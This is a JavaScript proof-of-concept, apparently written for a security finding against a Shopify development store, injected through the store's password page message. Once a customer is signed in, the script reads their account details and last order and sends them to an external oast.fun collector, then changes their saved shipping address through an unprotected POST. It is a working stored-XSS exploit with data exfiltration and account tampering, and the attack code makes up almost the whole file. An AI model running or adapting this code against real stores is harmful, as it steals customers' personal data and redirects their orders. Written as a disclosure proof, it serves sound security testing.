// Security test, finding 4739. Runs only on our own development store, with a made-up customer.
// Loaded by the password page message, which a staff member whose only app is Launchpad saved through a Launchpad event.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran || localStorage.zq4739) return; self.zqran = 1;
  // the attacker collects the results on a web server; no attacker page is involved
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90ie6x5arkpbeh9f.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const S = t => new Promise(r => setTimeout(r, t));
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const txt = d => { const m = d.querySelector('main') || d.body; m.querySelectorAll('script,style,svg,select').forEach(x => x.remove()); return m.textContent.replace(/\s+/g, ' ').trim(); };
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. while the store is locked for this visitor, every other page redirects to /password: wait until it opens
  for (let i = 0; i < 720; i++) { const r = await fetch('/account/addresses'); if (r.ok && !/\/password/.test(r.url)) break; if (!i) say('store is locked for this visitor, waiting'); await S(5000); }
  // 2. read the signed-in customer's account page and last order
  const a = await page('/account'), o = a.querySelector('a[href*="/account/orders/"]');
  say('ACCOUNT: ' + txt(a).slice(0, 500));
  if (o) say('ORDER: ' + txt(await page(new URL(o.getAttribute('href'), location.href).pathname)).slice(0, 700));
  // 3. change the saved address: no token, CAPTCHA or password is asked for
  const forms = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].filter(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = (await forms())[0];
  if (!f) return say('no signed-in customer with a saved address');
  const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
  say('SAVED ADDRESS BEFORE: ' + show(f));
  d.set('address[address1]', 'Jalan Penyerang 99');
  d.set('address[country]', v('country') || 'Indonesia');
  d.set('address[province]', v('province') || 'Banten');
  const u = new URL(f.getAttribute('action'), location.href).pathname;
  const r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
  say('POST ' + u + ' -> ' + r.status);
  say('SAVED ADDRESS AFTER, read again from the server: ' + show((await forms())[0]));
  localStorage.zq4739 = 1; // once per browser is enough for the test
})();
